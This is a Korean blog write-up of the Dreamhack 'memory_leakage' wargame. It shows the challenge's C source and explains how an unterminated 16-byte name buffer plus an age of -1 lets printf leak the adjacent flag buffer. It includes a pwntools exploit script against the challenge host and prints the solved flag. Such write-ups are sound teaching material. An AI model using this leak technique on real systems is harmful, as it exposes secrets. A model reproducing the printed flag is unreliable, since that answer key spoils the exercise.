---
title: "[Dreamhack] memory_leakage Write-Up"
date: 2026-12-04 21:09:40 +0900
categories: [CTF / Wargame, System Hacking]
tags: [dreamhack, system-hacking, memory-leak, writeup]
toc: true
---

> 16바이트 `name` 버퍼에 널 종료 문자 없이 값을 채우고, 인접한 `age`를 `-1`(`0xFFFFFFFF`)로 만들어 `printf("%s", my_page.name)`로 뒤에 붙어 있는 `flag_buf`까지 읽어내는 문제입니다. (원본 작성일: 2026-11-09)

## 1. 문제 정보

| 항목 | 내용 |
| :--- | :--- |
| **플랫폼** | Dreamhack |
| **URL** | <https://dreamhack.io/wargame/challenges/69> |
| **분야** | System Hacking |
| **파일** | `memory_leakage.c` (1KB) |

---

## 2. 분석

### 소스 코드 (`memory_leakage.c`)

```c
struct my_page {
    char name[16];
    int age;
};

int main()
{
    struct my_page my_page;
    char flag_buf[56];
    int idx;

    memset(flag_buf, 0, sizeof(flag_buf));

    initialize();

    while(1) {
        printf("1. Join\n");
        printf("2. Print information\n");
        printf("3. GIVE ME FLAG!\n");
        printf("> ");
        scanf("%d", &idx);
        switch(idx) {
            case 1:
                printf("Name: ");
                read(0, my_page.name, sizeof(my_page.name));

                printf("Age: ");
                scanf("%d", &my_page.age);
                break;
            case 2:
                printf("Name: %s\n", my_page.name);
                printf("Age: %d\n", my_page.age);
                break;
            case 3:
                fp = fopen("/flag", "r");
                fread(flag_buf, 1, 56, fp);
                break;
            default:
                break;
        }
    }
}
```

- 1번(Join) 메뉴의 `read(0, my_page.name, sizeof(my_page.name))`는 16바이트를 꽉 채워 입력하면 널 종료 문자(`\0`)가 들어갈 공간이 없다.
- 2번(Print information) 메뉴는 `printf("%s\n", my_page.name)`으로 출력하므로 널 바이트가 나올 때까지 이어지는 메모리를 계속 출력한다.
- 디버깅으로 스택 주소를 확인한 결과:
  - `name` = `[ebp-0x58]`
  - `age` = `[ebp-0x48]` (`name`과 정확히 16바이트 차이)
  - `flag_buf` = `[ebp-0x44]` (`age`와 4바이트 차이)
- 메모리상 `my_page.name` → `my_page.age` → `flag_buf` 순으로 빈틈없이 이어져 있으므로, `age`에도 널 바이트가 없도록 값을 채우면 `flag_buf` 내용까지 한 번에 출력된다.

---

## 3. 익스플로잇 / 풀이

1. 1번 메뉴로 `name`을 `b"A" * 16`, `age`를 `-1`(`0xFFFFFFFF`, 널 바이트 없음)로 입력한다.
2. 3번 메뉴로 `flag_buf`에 `/flag` 내용을 읽어들인다.
3. 2번 메뉴로 `Name: ` 뒤를 출력받은 뒤, 앞의 `name(16) + age(4)` 20바이트를 잘라내어 플래그를 추출한다.

```python
from pwn import *

p = remote("host3.dreamhack.games", 15218)

def join(name, age):
    p.sendlineafter(b"> ", b"1")
    p.sendafter(b"Name: ", name)
    p.sendlineafter(b"Age: ", str(age).encode())

def give_flag():
    p.sendlineafter(b"> ", b"3")

def print_info():
    p.sendlineafter(b"> ", b"2")
    p.recvuntil(b"Name: ")
    return p.recvline()

join(b"A" * 16, -1)
give_flag()
leak = print_info()

flag = leak[16 + 4:]
print(flag)
```

---

## 4. 실행 결과

### Flag (마우스를 올리면 확인 가능)

`DH{a77ae81944bbbe70adb10d98dc191379}`{: .flag-spoiler }
